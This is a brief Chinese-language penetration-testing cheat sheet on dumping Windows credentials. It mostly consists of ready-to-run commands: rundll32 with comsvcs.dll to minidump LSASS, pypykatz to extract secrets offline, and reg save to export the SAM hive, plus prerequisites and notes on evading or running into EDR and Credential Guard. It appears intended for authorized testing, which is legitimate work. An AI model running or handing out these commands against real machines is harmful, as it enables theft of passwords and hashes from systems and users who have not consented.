# Windows 凭据转储（LSASS / SAM / DPAPI）

- 结论：优先 LSASS minidump 再离线解析；SAM/SECURITY 需 SYSTEM；DPAPI 需用户口令或域备份键才能解。
- 关键步骤/参数：
  1. 权限确认：`whoami /groups | findstr /i "admin"`
  2. LSASS 转储：`rundll32 C:\windows\system32\comsvcs.dll, MiniDump <lsass_pid> C:\temp\l.dmp full`
  3. 离线解析：`pypykatz lsa minidump C:\temp\l.dmp`
  4. SAM/SECURITY：`reg save HKLM\SAM C:\temp\sam.hiv`（需 SYSTEM）；或 secretsdump 一并导出
- 适用版本/前提：持有管理员/SYSTEM；目标未启用 Credential Guard 等强保护。
- 失效条件/坑：LSA 保护/Credential Guard 下明文不可得；EDR 可能拦截 comsvcs 调用；dump 属敏感数据，用完即清、报告脱敏。
- 来源（URL + 日期）：Microsoft 官方文档（comsvcs/reg save）＋ pypykatz 项目文档（以本地日期标注）。
- 本地验证（命令 + 输出摘要）：在自有测试机执行并记录 `Get-FileHash`、时间戳、清理步骤。
- 关联技能：ztl-pentest / ztl-evidence
